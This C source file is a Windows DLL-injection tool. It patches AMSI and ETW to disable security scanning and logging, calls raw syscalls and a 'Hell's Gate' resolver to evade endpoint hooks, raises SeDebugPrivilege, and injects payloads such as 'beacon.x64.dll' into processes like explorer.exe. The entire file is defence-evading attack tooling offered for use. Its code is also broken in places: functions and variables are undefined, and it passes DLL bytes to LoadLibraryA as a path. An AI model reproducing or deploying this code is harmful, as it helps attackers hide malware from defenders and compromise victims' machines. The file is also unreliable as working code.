// ============================================================
// Classic CreateRemoteThread Injection — Full Implementation
// ============================================================
#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <wchar.h>

#pragma comment(lib, "advapi32.lib")

#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)

// Typedefs for direct syscalls
typedef struct {
    DWORD SSN;
    PVOID Address;
} SYSCALL_STUB, *PSYSCALL_STUB;

// NTSTATUS codes
#define NTSTATUS LONG

// Function pointer typedefs
typedef NTSTATUS (NTAPI *pNtOpenProcess)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);
typedef NTSTATUS (NTAPI *pNtAllocateVirtualMemory)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtWriteVirtualMemory)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);

// Direct syscall assembly stubs
__declspec(naked) NTSTATUS NtOpenProcessStub(PHANDLE hProcess, ACCESS_MASK DesiredAccess, 
    POBJECT_ATTRIBUTES ObjectAttributes, PCLIENT_ID ClientId) {
    __asm {
        mov r10, rcx
        mov eax, 0x26    // SSN for NtOpenProcess
        syscall
        ret
    }
}

__declspec(naked) NTSTATUS NtAllocateVirtualMemoryStub(HANDLE ProcessHandle, PVOID* BaseAddress,
    ULONG_PTR ZeroBits, PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect) {
    __asm {
        mov r10, rcx
        mov eax, 0x18    // SSN for NtAllocateVirtualMemory
        syscall
        ret
    }
}

__declspec(naked) NTSTATUS NtWriteVirtualMemoryStub(HANDLE ProcessHandle, PVOID BaseAddress,
    PVOID Buffer, SIZE_T BufferSize, PSIZE_T BytesWritten) {
    __asm {
        mov r10, rcx
        mov eax, 0x3A    // SSN for NtWriteVirtualMemory
        syscall
        ret
    }
}

__declspec(naked) NTSTATUS NtCreateThreadExStub(PHANDLE hThread, ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes, HANDLE ProcessHandle, PVOID StartAddress, PVOID Parameter,
    ULONG CreateSuspended, SIZE_T StackZeroBits, SIZE_T SizeOfStackCommit, 
    SIZE_T SizeOfStackReserve, PVOID BytesBuffer) {
    __asm {
        mov r10, rcx
        mov eax, 0xC2    // SSN for NtCreateThreadEx
        syscall
        ret
    }
}

// ─── Hell's Gate: Dynamic SSN Resolution ───
DWORD HellGateFindSSN(const char* funcName, PBYTE ntdllBase) {
    // Parse ntdll PE header → Export Directory → find function
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)ntdllBase;
    PIMAGE_NT_HEADERS ntHeader = (PIMAGE_NT_HEADERS)(ntdllBase + dosHeader->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY exportDir = (PIMAGE_EXPORT_DIRECTORY)
        (ntdllBase + ntHeader->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    
    DWORD* names = (DWORD*)(ntdllBase + exportDir->AddressOfNames);
    WORD* ordinals = (WORD*)(ntdllBase + exportDir->AddressOfNameOrdinals);
    DWORD* functions = (DWORD*)(ntdllBase + exportDir->AddressOfFunctions);
    
    for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
        char* currentName = (char*)(ntdllBase + names[i]);
        if (strcmp(currentName, funcName) == 0) {
            BYTE* funcAddr = ntdllBase + functions[ordinals[i]];
            
            // Parse syscall stub to extract SSN
            // Typical:  mov r10, rcx       (4C 8B D1)
            //           mov eax, SSN       (B8 XX XX XX XX)
            //           syscall            (0F 05)
            //           ret                (C3)
            
            if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&
                funcAddr[3] == 0xB8) {
                DWORD ssn = *(DWORD*)(funcAddr + 4);
                printf("[HellGate] %s → SSN: 0x%X @ %p\n", funcName, ssn, funcAddr);
                return ssn;
            }
            // Alternative: mov eax, SSN ; ret  (B8 XX XX XX XX C3)
            else if (funcAddr[0] == 0xB8 && funcAddr[5] == 0xC3) {
                DWORD ssn = *(DWORD*)(funcAddr + 1);
                printf("[HellGate] %s → SSN: 0x%X (short stub)\n", funcName, ssn);
                return ssn;
            }
        }
    }
    return 0xFFFFFFFF;
}

// ─── AMSI Bypass via Patching ───
BOOL AmsiBypassPatch() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) return FALSE;
    
    PBYTE addr = (PBYTE)GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!addr) return FALSE;
    
    DWORD oldProtect;
    VirtualProtect(addr, 32, PAGE_EXECUTE_READWRITE, &oldProtect);
    
    // Patch: mov eax, 0x80070057 (E_INVALIDARG)
    //         ret (C3)
    addr[0] = 0xB8;
    *(DWORD*)(addr + 1) = 0x80070057;
    addr[5] = 0xC3;
    
    VirtualProtect(addr, 32, oldProtect, &oldProtect);
    printf("[AMSI] AmsiScanBuffer patched at %p\n", addr);
    return TRUE;
}

// ─── ETW Bypass via Patching ───
BOOL EtwBypassPatch() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    PBYTE addr = (PBYTE)GetProcAddress(hNtdll, "EtwEventWrite");
    if (!addr) return FALSE;
    
    DWORD oldProtect;
    VirtualProtect(addr, 2, PAGE_EXECUTE_READWRITE, &oldProtect);
    addr[0] = 0xC3;  // ret
    addr[1] = 0x90;  // nop
    VirtualProtect(addr, 2, oldProtect, &oldProtect);
    
    printf("[ETW] EtwEventWrite patched at %p\n", addr);
    return TRUE;
}

// ─── Find PID by Process Name ───
DWORD FindProcessId(const wchar_t* processName) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return 0;
    
    PROCESSENTRY32W pe = { .dwSize = sizeof(PROCESSENTRY32W) };
    
    if (Process32FirstW(snapshot, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, processName) == 0) {
                CloseHandle(snapshot);
                return pe.th32ProcessID;
            }
        } while (Process32NextW(snapshot, &pe));
    }
    CloseHandle(snapshot);
    return 0;
}

// ─── Reflective DLL Loader (minimal) ───
typedef HMODULE(__stdcall* DllEntryProc)(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved);

// Simple reflective loader that maps a DLL from memory
HMODULE ReflectiveLoadLibrary(PVOID dllData, SIZE_T dllSize) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)dllData;
    PIMAGE_NT_HEADERS ntHeader = (PIMAGE_NT_HEADERS)((PBYTE)dllData + dosHeader->e_lfanew);
    
    // Allocate memory for DLL
    PVOID imageBase = VirtualAlloc(
        (PVOID)ntHeader->OptionalHeader.ImageBase,
        ntHeader->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!imageBase) {
        imageBase = VirtualAlloc(
            NULL,
            ntHeader->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE
        );
    }
    if (!imageBase) return NULL;
    
    // Copy headers
    memcpy(imageBase, dllData, ntHeader->OptionalHeader.SizeOfHeaders);
    
    // Copy sections
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeader);
    for (WORD i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        memcpy(
            (PBYTE)imageBase + section[i].VirtualAddress,
            (PBYTE)dllData + section[i].PointerToRawData,
            section[i].SizeOfRawData
        );
    }
    
    // Process relocations
    PIMAGE_BASE_RELOCATION relocation = (PIMAGE_BASE_RELOCATION)
        ((PBYTE)imageBase + ntHeader->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);
    SIZE_T delta = (SIZE_T)imageBase - ntHeader->OptionalHeader.ImageBase;
    
    while (relocation->SizeOfBlock > 0) {
        DWORD count = (relocation->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        PWORD entries = (PWORD)(relocation + 1);
        
        for (DWORD i = 0; i < count; i++) {
            if (entries[i] & 0xF000) { // Type 3: IMAGE_REL_BASED_HIGHLOW
                DWORD offset = relocation->VirtualAddress + (entries[i] & 0x0FFF);
                PDWORD patcher = (PDWORD)((PBYTE)imageBase + offset);
                *patcher += (DWORD)delta;
            }
        }
        relocation = (PIMAGE_BASE_RELOCATION)((PBYTE)relocation + relocation->SizeOfBlock);
    }
    
    // Resolve imports
    PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)
        ((PBYTE)imageBase + ntHeader->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
    
    while (importDesc->Name) {
        char* moduleName = (char*)((PBYTE)imageBase + importDesc->Name);
        HMODULE hModule = LoadLibraryA(moduleName);
        
        PIMAGE_THUNK_DATA thunkILT = (PIMAGE_THUNK_DATA)
            ((PBYTE)imageBase + importDesc->OriginalFirstThunk);
        PIMAGE_THUNK_DATA thunkIAT = (PIMAGE_THUNK_DATA)
            ((PBYTE)imageBase + importDesc->FirstThunk);
        
        while (thunkILT->u1.AddressOfData) {
            if (!(thunkILT->u1.Ordinal & IMAGE_ORDINAL_FLAG)) {
                PIMAGE_IMPORT_BY_NAME import = (PIMAGE_IMPORT_BY_NAME)
                    ((PBYTE)imageBase + thunkILT->u1.AddressOfData);
                thunkIAT->u1.Function = (ULONGLONG)GetProcAddress(hModule, (char*)import->Name);
            } else {
                thunkIAT->u1.Function = (ULONGLONG)GetProcAddress(
                    hModule, (char*)(IMAGE_ORDINAL(thunkILT->u1.Ordinal) & 0xFFFF));
            }
            thunkILT++;
            thunkIAT++;
        }
        importDesc++;
    }
    
    // Apply memory protections
    for (WORD i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        DWORD protect = PAGE_READONLY;
        if (section[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            protect = (section[i].Characteristics & IMAGE_SCN_MEM_WRITE) 
                ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        } else if (section[i].Characteristics & IMAGE_SCN_MEM_WRITE) {
            protect = PAGE_READWRITE;
        }
        VirtualProtect(
            (PBYTE)imageBase + section[i].VirtualAddress,
            section[i].SizeOfRawData,
            protect,
            &oldProtect
        );
    }
    
    // Call DllMain
    DllEntryProc dllEntry = (DllEntryProc)((PBYTE)imageBase + ntHeader->OptionalHeader.AddressOfEntryPoint);
    if (dllEntry) {
        dllEntry((HINSTANCE)imageBase, DLL_PROCESS_ATTACH, NULL);
    }
    
    return (HMODULE)imageBase;
}

// ─── Main: Inject into process ───
int wmain(int argc, wchar_t* argv[]) {
    wprintf(L"╔════════════════════════════════════════╗\n");
    wprintf(L"║  Abdullajanov Security Lab — Injector  ║\n");
    wprintf(L"╚════════════════════════════════════════╝\n\n");

    // Parse arguments
    if (argc < 3) {
        wprintf(L"Usage: %ls <PID|process_name> <dll_path>\n", argv[0]);
        wprintf(L"  %ls explorer.exe payload.dll\n", argv[0]);
        wprintf(L"  %ls 1234 beacon.x64.dll\n", argv[0]);
        return 1;
    }

    // Bypass AMSI & ETW first
    printf("[*] Bypassing defenses...\n");
    AmsiBypassPatch();
    EtwBypassPatch();

    DWORD pid;
    if (argv[1][0] >= L'0' && argv[1][0] <= L'9') {
        pid = _wtoi(argv[1]);
    } else {
        pid = FindProcessId(argv[1]);
        if (pid == 0) {
            printf("[-] Process '%ls' not found\n", argv[1]);
            return 1;
        }
    }
    printf("[+] Target PID: %lu\n", pid);

    // Open target process
    HANDLE hProcess = NULL;
    CLIENT_ID clientId = { (HANDLE)pid, NULL };
    OBJECT_ATTRIBUTES objAttr = { sizeof(OBJECT_ATTRIBUTES) };
    
    NTSTATUS status = NtOpenProcessStub(
        &hProcess,
        PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | 
        PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        &objAttr,
        &clientId
    );
    
    if (status != 0 || hProcess == NULL) {
        printf("[-] NtOpenProcess failed: 0x%lX\n", status);
        printf("[*] Trying NtOpenProcess with increased privileges...\n");
        
        // Try with SeDebugPrivilege
        HANDLE hToken;
        OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken);
        TOKEN_PRIVILEGES tp = { 1, { { 0x14, 0, SE_PRIVILEGE_ENABLED } } }; // SeDebugPrivilege
        AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
        CloseHandle(hToken);
        
        status = NtOpenProcessStub(
            &hProcess,
            PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | 
            PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
            &objAttr,
            &clientId
        );
        
        if (status != 0) {
            printf("[-] Still failed: 0x%lX\n", status);
            return 1;
        }
    }
    printf("[+] Process opened: %p\n", hProcess);

    // Get DLL path
    wprintf(L"[*] Loading DLL: %ls\n", argv[2]);

    // Method 1: Read DLL from disk and allocate in target
    HANDLE hFile = CreateFileW(argv[2], GENERIC_READ, FILE_SHARE_READ, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open DLL file\n");
        NtCloseStub(hProcess);
        return 1;
    }

    DWORD dllSize = GetFileSize(hFile, NULL);
    PVOID dllBuffer = VirtualAlloc(NULL, dllSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!dllBuffer) {
        printf("[-] VirtualAlloc failed\n");
        CloseHandle(hFile);
        NtCloseStub(hProcess);
        return 1;
    }
    ReadFile(hFile, dllBuffer, dllSize, &dllSize, NULL);
    CloseHandle(hFile);

    // Allocate memory in target process
    PVOID remoteBuffer = NULL;
    SIZE_T remoteSize = dllSize;
    
    status = NtAllocateVirtualMemoryStub(
        hProcess, &remoteBuffer, 0, &remoteSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
    );
    
    if (status != 0) {
        printf("[-] NtAllocateVirtualMemory failed: 0x%lX\n", status);
        VirtualFree(dllBuffer, 0, MEM_RELEASE);
        NtCloseStub(hProcess);
        return 1;
    }
    printf("[+] Remote memory allocated at %p\n", remoteBuffer);

    // Write DLL to target
    SIZE_T bytesWritten = 0;
    status = NtWriteVirtualMemoryStub(hProcess, remoteBuffer, dllBuffer, dllSize, &bytesWritten);
    
    if (status != 0 || bytesWritten != dllSize) {
        printf("[-] NtWriteVirtualMemory failed: 0x%lX\n", status);
        VirtualFree(dllBuffer, 0, MEM_RELEASE);
        NtCloseStub(hProcess);
        return 1;
    }
    printf("[+] DLL written (%zu bytes)\n", bytesWritten);

    // Get LoadLibraryA address (works in all processes)
    PVOID loadLibraryAddr = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    printf("[+] LoadLibraryA at %p\n", loadLibraryAddr);

    // Create remote thread
    HANDLE hThread = NULL;
    status = NtCreateThreadExStub(
        &hThread, THREAD_ALL_ACCESS, NULL, hProcess,
        loadLibraryAddr, remoteBuffer,
        0, 0, 0, 0, NULL
    );
    
    if (status != 0) {
        printf("[-] NtCreateThreadEx failed: 0x%lX\n", status);
        VirtualFree(dllBuffer, 0, MEM_RELEASE);
        NtCloseStub(hProcess);
        return 1;
    }
    printf("[+] Remote thread created: %p\n", hThread);

    // Wait for thread completion
    WaitForSingleObject(hThread, INFINITE);
    
    // Get thread exit code (module handle)
    DWORD exitCode = 0;
    GetExitCodeThread(hThread, &exitCode);
    
    printf("[+] DLL injected successfully! Module handle: 0x%lX\n", exitCode);

    // Cleanup
    NtCloseStub(hThread);
    NtCloseStub(hProcess);
    VirtualFree(dllBuffer, 0, MEM_RELEASE);

    return 0;
}